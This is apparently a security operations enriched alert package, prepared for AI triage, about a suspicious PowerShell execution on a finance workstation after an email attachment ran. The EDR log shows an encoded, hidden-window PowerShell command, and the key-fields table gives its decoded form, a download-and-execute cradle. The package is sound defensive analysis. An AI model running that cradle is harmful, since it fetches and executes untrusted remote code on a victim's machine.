# Enriched Alert Package — Alert 1

## Raw log snippet (EDR process creation event)

```
2026-07-06T21:47:03Z host=WKS-FIN-014 user=CORP\j.omalley
event=ProcessCreate
ParentImage=C:\Windows\System32\cmd.exe
Image=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine=powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgA1ADAALwBhAC4AcABzADEAJwApAA==
ParentCommandLine=cmd.exe /c "C:\Users\j.omalley\Downloads\invoice_report.exe"
IntegrityLevel=Medium
```

## Key fields pulled out

| Field | Value |
|---|---|
| User | j.omalley (Finance dept, standard user — not admin) |
| Device | WKS-FIN-014 |
| Process | powershell.exe, spawned by cmd.exe, spawned by invoice_report.exe |
| Flags | `-nop` (no profile), `-w hidden` (hidden window), `-enc` (base64-encoded command) |
| Decoded command | `IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.50/a.ps1')` |
| Internal IP | 10.12.4.87 |
| Destination IP | 192.168.1.50 (not a known corporate host — flagged as unrecognized in asset inventory) |
| Timestamp | 2026-07-06 21:47:03 UTC (outside business hours — office closes 18:00) |

## Additional context pulled from surrounding logs

- **Parent process chain is unusual**: the PowerShell command was launched by `invoice_report.exe`, a file downloaded to the Downloads folder ~4 minutes earlier from an email attachment (per mail gateway log).
- **No recent failed logins** for j.omalley — this doesn't look like credential compromise via brute force.
- **Off-hours activity**: user's normal login pattern is 08:00–17:30 UTC; this occurred at 21:47 UTC.
- **Geo-location**: login session originated from the user's normal home IP range (VPN), consistent with the user being logged in — this looks like it ran on the user's own session, not a separate attacker session.
- **Destination IP 192.168.1.50** does not resolve to any known internal asset and is not in the corporate CMDB.

## Normal vs. suspicious

| Signal | Assessment |
|---|---|
| User identity / session | Normal — legitimate, authenticated session |
| Process ancestry (cmd → powershell, spawned by a downloaded .exe) | **Suspicious** |
| Encoded, hidden-window PowerShell | **Suspicious** — classic obfuscation pattern |
| Outbound request to unrecognized internal-looking IP | **Suspicious** |
| Timing (off-hours) | **Suspicious**, though not conclusive alone |

**Deliverable: enriched alert package above — this is what gets pasted into the AI triage prompt.**
